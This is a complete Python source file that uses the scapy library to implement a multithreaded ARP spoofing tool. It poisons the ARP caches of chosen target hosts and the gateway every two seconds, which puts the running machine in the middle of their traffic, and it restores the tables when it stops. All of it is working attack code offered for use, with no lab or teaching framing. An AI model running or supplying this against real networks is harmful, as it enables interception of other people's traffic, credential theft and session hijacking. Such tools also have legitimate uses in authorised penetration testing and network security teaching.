import time
import logging
from threading import Thread, Event
from scapy.all import ARP, Ether, srp, send, conf

conf.verb = 0

logger = logging.getLogger(__name__)


class ARPSpoofer:
    def __init__(self, interface=None):
        self.interface = interface
        self.spoofing_threads = []
        self.stop_event = Event()
        self.targets = {}
        self.gateway_ip = None
        self.gateway_mac = None

    def get_mac(self, ip_address):
        try:
            arp_request = ARP(pdst=ip_address)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast / arp_request

            answered_list = srp(arp_request_broadcast, timeout=2, verbose=False, iface=self.interface)[0]

            if answered_list:
                return answered_list[0][1].hwsrc
            return None
        except Exception as e:
            logger.error(f"Error getting MAC for {ip_address}: {e}")
            return None

    def spoof(self, target_ip, spoof_ip, target_mac):
        try:
            packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
            send(packet, verbose=False, iface=self.interface)
        except Exception as e:
            logger.error(f"Error spoofing {target_ip}: {e}")

    def restore(self, target_ip, gateway_ip, target_mac, gateway_mac):
        try:
            packet = ARP(op=2, pdst=target_ip, hwdst=target_mac,
                        psrc=gateway_ip, hwsrc=gateway_mac)
            send(packet, count=5, verbose=False, iface=self.interface)

            packet = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                        psrc=target_ip, hwsrc=target_mac)
            send(packet, count=5, verbose=False, iface=self.interface)

            logger.info(f"Restored ARP tables for {target_ip}")
        except Exception as e:
            logger.error(f"Error restoring ARP for {target_ip}: {e}")

    def _spoofing_loop(self, target_ip, target_mac):
        logger.info(f"Starting ARP spoofing for {target_ip}")

        while not self.stop_event.is_set():
            self.spoof(target_ip, self.gateway_ip, target_mac)
            self.spoof(self.gateway_ip, target_ip, self.gateway_mac)
            time.sleep(2)

    def add_target(self, target_ip):
        if not self.gateway_ip or not self.gateway_mac:
            logger.error("Gateway not set. Call set_gateway() first.")
            return False

        target_mac = self.get_mac(target_ip)
        if not target_mac:
            logger.error(f"Could not find MAC address for {target_ip}")
            return False

        self.targets[target_ip] = target_mac

        thread = Thread(target=self._spoofing_loop, args=(target_ip, target_mac))
        thread.daemon = True
        thread.start()
        self.spoofing_threads.append(thread)

        logger.info(f"Added target {target_ip} ({target_mac})")
        return True

    def set_gateway(self, gateway_ip):
        gateway_mac = self.get_mac(gateway_ip)
        if not gateway_mac:
            logger.error(f"Could not find MAC address for gateway {gateway_ip}")
            return False

        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac

        logger.info(f"Gateway set to {gateway_ip} ({gateway_mac})")
        return True

    def start_spoofing(self, gateway_ip, target_ips):
        if not self.set_gateway(gateway_ip):
            return False

        success_count = 0
        for target_ip in target_ips:
            if self.add_target(target_ip):
                success_count += 1

        if success_count == 0:
            logger.error("No targets were added successfully")
            return False

        logger.info(f"ARP spoofing started for {success_count} target(s)")
        return True

    def stop_spoofing(self):
        logger.info("Stopping ARP spoofing...")

        self.stop_event.set()

        for thread in self.spoofing_threads:
            thread.join(timeout=3)

        for target_ip, target_mac in self.targets.items():
            self.restore(target_ip, self.gateway_ip, target_mac, self.gateway_mac)

        logger.info("ARP spoofing stopped and ARP tables restored")

    def is_spoofing(self):
        return not self.stop_event.is_set() and len(self.spoofing_threads) > 0
